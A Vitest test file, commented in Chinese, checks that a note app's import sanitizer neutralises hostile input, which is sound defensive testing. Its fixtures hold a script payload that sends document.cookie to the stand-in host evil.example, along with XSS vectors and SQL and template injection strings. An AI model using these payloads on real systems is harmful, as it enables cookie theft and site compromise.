import { describe, expect, it } from "vitest";
import {
    IMPORT_SECURITY_LIMITS,
    assertImportJsonWithinLimits,
    assertImportSizeWithinLimit,
    assertImportTextWithinLimits,
    exceedsJsonTextNestingDepth,
    sanitizeEmbedSqlParam,
    sanitizeImportedMarkdown,
    sanitizeRowLogHtml,
} from "@/core/import-sanitize";
import {
    buildEntityDocMarkdown,
    buildEntityRowLogsSectionMarkdown,
    buildEntitySqlEmbedMarkdown,
    buildEntitySummarySectionMarkdown,
} from "@/core/entity-doc-binding";
import {
    buildVehicleDiarySqlSectionMarkdown,
    cleanLifelogBody,
    formatActiveMemosMarkdown,
    formatDailyJournalMarkdown,
    formatRowLogEntryLine,
} from "@/core/doc-sync";
import { renderTemplate } from "@/core/templates";

const JS_EMBED = "{{//!js fetch('https://evil.example/?c=' + document.cookie)}}";

describe("T-P0-12 home 导入净化基线", () => {
    it("中和 JS/普通查询嵌入、内联 HTML、callout 与超级块围栏，保留代码块与行内代码", () => {
        const raw = [
            `标题 ${JS_EMBED} <img src=x onerror=alert(1)>`,
            "> [!NOTE] callout 注入",
            "{{SELECT * FROM blocks LIMIT 10}}",
            "```ts",
            "function clone<T>(x: T): T { return x; }",
            "```",
            "行内 `Array<T>` 与 1 < 2",
        ].join("\n");
        const out = sanitizeImportedMarkdown(raw);
        expect(out).not.toContain("{{//!js");
        expect(out).not.toContain("{{SELECT");
        expect(out).not.toContain("<img");
        expect(out).not.toMatch(/^\s*>\s*\[!NOTE\]/m);
        expect(out).toContain("\\[!NOTE]");
        expect(out).toContain("function clone<T>(x: T): T");
        expect(out).toContain("`Array<T>`");
        expect(out).toContain("1 < 2");
        expect(sanitizeImportedMarkdown("}}} {{{")).not.toContain("}}}");
        expect(sanitizeImportedMarkdown("}}} {{{")).not.toContain("{{{");
    });

    it("文本 / JSON 大小与嵌套深度上限：超限拒绝", () => {
        expect(() => assertImportSizeWithinLimit("a".repeat(20), "CSV 文件", { maxChars: 10 })).toThrow(/超过大小上限/);
        expect(() => assertImportTextWithinLimits("(".repeat(IMPORT_SECURITY_LIMITS.maxNestingDepth + 1), "导入内容")).toThrow(/嵌套层级超过上限/);
        expect(() => assertImportTextWithinLimits("<div>".repeat(IMPORT_SECURITY_LIMITS.maxNestingDepth + 1), "导入内容")).toThrow(/嵌套层级超过上限/);

        const deepJson = "[".repeat(10) + "]".repeat(10);
        expect(exceedsJsonTextNestingDepth(deepJson, 8)).toBe(true);
        expect(exceedsJsonTextNestingDepth(deepJson, 10)).toBe(false);
        expect(exceedsJsonTextNestingDepth('{"a":"[[[[[[[[[[[[[[[[[[[[[[["}', 5)).toBe(false);
        expect(() => assertImportJsonWithinLimits(deepJson, "设置备份", { maxDepth: 8 })).toThrow(/嵌套层级超过上限/);
        expect(() => assertImportJsonWithinLimits("x".repeat(20), "设置备份", { maxChars: 10 })).toThrow(/超过大小上限/);
    });

    it("SQL 嵌入参数白名单：去花括号/换行/控制符，单引号双写并截断", () => {
        const evil = "nb'} OR 1=1 --\n}} {{//!js alert(1)";
        const safe = sanitizeEmbedSqlParam(evil);
        expect(safe).toContain("''");
        expect(safe).not.toContain("}");
        expect(safe).not.toContain("{");
        expect(safe).not.toContain("\n");
        expect(sanitizeEmbedSqlParam("a".repeat(300)).length).toBe(IMPORT_SECURITY_LIMITS.maxSqlParamChars);
        expect(sanitizeEmbedSqlParam("nb-2027")).toBe("nb-2027");
    });

    it("台账流水行 HTML 白名单：剥离脚本/事件/外链，保留受控 span 与 uiIcon SVG", () => {
        const evil = `<img src=x onerror=alert(1)><script>alert(2)</script><span style="color:var(--lv-ok);font-weight:600">安全</span><a href="javascript:alert(3)">link</a><svg viewBox="0 0 16 16" onload="alert(4)"><path d="M1 1L2 2" onclick="alert(5)"/></svg>`;
        const safe = sanitizeRowLogHtml(evil);
        expect(safe).not.toContain("<img");
        expect(safe).not.toContain("<script");
        expect(safe).not.toMatch(/<[a-z][^>]*\sonerror/i);
        expect(safe).not.toContain("onload");
        expect(safe).not.toContain("onclick");
        expect(safe).not.toMatch(/href\s*=\s*["']?\s*javascript:/i);
        expect(safe).not.toContain("<a ");
        expect(safe).toContain("<span style=\"color:var(--lv-ok);font-weight:600\">安全</span>");
        expect(safe).toContain("<svg viewbox=\"0 0 16 16\"><path d=\"M1 1L2 2\" /></svg>");
        expect(sanitizeRowLogHtml(`<span style="background:url(javascript:alert(1))">x</span>`)).not.toContain("url(");
        expect(sanitizeRowLogHtml(`普通文本 <img src=x onerror=alert(1)`)).not.toContain("<img");
    });
});

describe("T-P0-12 home 实体文档 / 迁移写出链路", () => {
    it("实体摘要/流水文档净化恶意标题、字段与流水值，保留合法 SQL 嵌入并白名单化参数", () => {
        const md = buildEntityDocMarkdown({
            moduleId: "insurance",
            itemID: "row-ins'}} {{//!js alert(1)",
            docId: "doc-1",
            title: `恶意 <img src=x onerror=alert(1)> ${JS_EMBED} > [!NOTE] x`,
            row: {
                itemID: "row-ins",
                cells: {
                    "c-name": { type: "text", text: { content: `<script>alert(2)</script> {{SELECT * FROM blocks}}` } },
                    "c-pol": { type: "text", text: { content: `<svg onload=alert(3)> 保单` } },
                },
            },
            columns: { name: "c-name", policy_no: "c-pol" },
            rowLog: {
                checks: [{ date: "2027-01-02", result: `<img src=x onerror=alert(4)> {{//!js alert(5)}}` }],
            },
        });
        expect(md).not.toContain("<img");
        expect(md).not.toContain("<script");
        expect(md).not.toContain("<svg");
        expect(md).not.toContain("{{//!js");
        // 用户单元格注入的通用查询嵌入已被打断；仅保留受控业务 SQL 嵌入行
        expect(md).not.toContain("{{SELECT * FROM blocks}}");
        expect(md).not.toMatch(/^\s*>\s*\[!NOTE\]/m);

        // 合法业务 SQL 嵌入保持单行可识别，参数中不允许出现原始单引号逃逸 / 花括号闭合
        const embedLine = md.split("\n").find((line) => line.startsWith("{{SELECT")) ?? "";
        expect(embedLine).toContain("LIMIT 64}}");
        expect(embedLine).toContain("row-ins''");
        expect(embedLine).not.toContain("{{//!js");

        const directEmbed = buildEntitySqlEmbedMarkdown("row'}} {{//!js alert(1)", "doc-1");
        const directLine = directEmbed.split("\n").find((line) => line.startsWith("{{SELECT")) ?? "";
        expect(directLine.endsWith("}}")).toBe(true);
        expect(directLine.split("{{").length).toBe(2);
    });

    it("摘要与流水区独立生成函数输出无活动 HTML / 查询嵌入", () => {
        const summary = buildEntitySummarySectionMarkdown({
            moduleId: "insurance",
            title: `<img src=x onerror=alert(1)> ${JS_EMBED}`,
            row: {
                itemID: "r1",
                cells: {
                    "c-name": { type: "text", text: { content: "正常 | 含竖线" } },
                },
            },
            columns: { name: "c-name" },
        });
        expect(summary).not.toContain("<img");
        expect(summary).not.toContain("{{//!js");
        expect(summary).toContain("正常 \\| 含竖线");

        const logsMd = buildEntityRowLogsSectionMarkdown({
            checks: [{ date: "2027-01-02", result: `<img src=x onerror=alert(9)> > [!TIP] 注入` }],
        });
        expect(logsMd).not.toContain("<img");
        expect(logsMd).not.toMatch(/^\s*>\s*\[!TIP\]/m);
        expect(logsMd).not.toContain("{{//!js");
    });

    it("模板变量替换前净化：恶意单元格值不成可执行嵌入或原始 HTML", () => {
        const out = renderTemplate("# {{name}}\n\n> {{date}} {{missing}}", {
            name: `<img src=x onerror=alert(1)> ${JS_EMBED}`,
            date: "2027-01-02",
        });
        expect(out).not.toContain("<img");
        expect(out).not.toContain("{{//!js");
        expect(out).toContain("`//!js fetch");
        expect(out).toContain("> 2027-01-02 ");
    });
});

describe("T-P0-12 home 日记 / 备忘 / 流水 Markdown 写出", () => {
    it("LifeLog 行净化恶意类型与正文，但保留合法格式与标签", () => {
        const line = formatRowLogEntryLine(
            "checks",
            { date: "2027-01-02", time: "09:30", result: `<img src=x onerror=alert(1)> ${JS_EMBED}` },
        );
        expect(line).not.toContain("<img");
        expect(line).not.toContain("{{//!js");
        expect(line).toMatch(/^09:30 /);
        expect(cleanLifelogBody("正常内容 #车辆")).toBe("正常内容 #车辆");
    });

    it("formatDailyJournalMarkdown / formatActiveMemosMarkdown 净化标题、分类、模块名与流水内容", () => {
        const md = formatDailyJournalMarkdown({
            docId: "doc-journal",
            memos: [
                {
                    id: "m-1",
                    title: `体检 <img src=x onerror=alert(1)> ${JS_EMBED}`,
                    dueDate: "2027-01-05",
                    category: "健康{}",
                    createdAt: "2027-01-01",
                },
            ],
            flowItems: [
                {
                    idKey: "f1",
                    date: "2027-01-02",
                    time: "09:00",
                    sortKey: "2027-01-02T09:00",
                    lifelogType: "备忘",
                    detailText: `<script>alert(2)</script> ${JS_EMBED}`,
                    docId: "doc-vehicles",
                    moduleTitle: `车辆 <img src=x onerror=alert(3)>`,
                },
            ],
        });
        expect(md).not.toContain("<img");
        expect(md).not.toContain("<script");
        expect(md).not.toContain("{{//!js");
        expect(md).toContain("## 📌 待办备忘与周期事项（1 项）");

        const activeMd = formatActiveMemosMarkdown([
            {
                id: `m'} {{//!js alert(4)`,
                title: `<img src=x onerror=alert(5)> 续保`,
                dueDate: "2027-01-08",
                category: `车险{}`,
                cycleDays: 365,
            },
        ], "doc-memos");
        expect(activeMd).not.toContain("<img");
        expect(activeMd).not.toContain("{{//!js");
        expect(activeMd).toContain("续保");
        expect(activeMd).toContain("每 365 天");
    });

    it("车辆日记业务 SQL 嵌入保持合法可执行，不被用户内容净化规则误伤", () => {
        const md = buildVehicleDiarySqlSectionMarkdown();
        expect(md).toContain("{{SELECT b.* FROM blocks b WHERE");
        expect(md.endsWith("}}")).toBe(true);
        expect(md).toContain("LIMIT 50");
    });
});
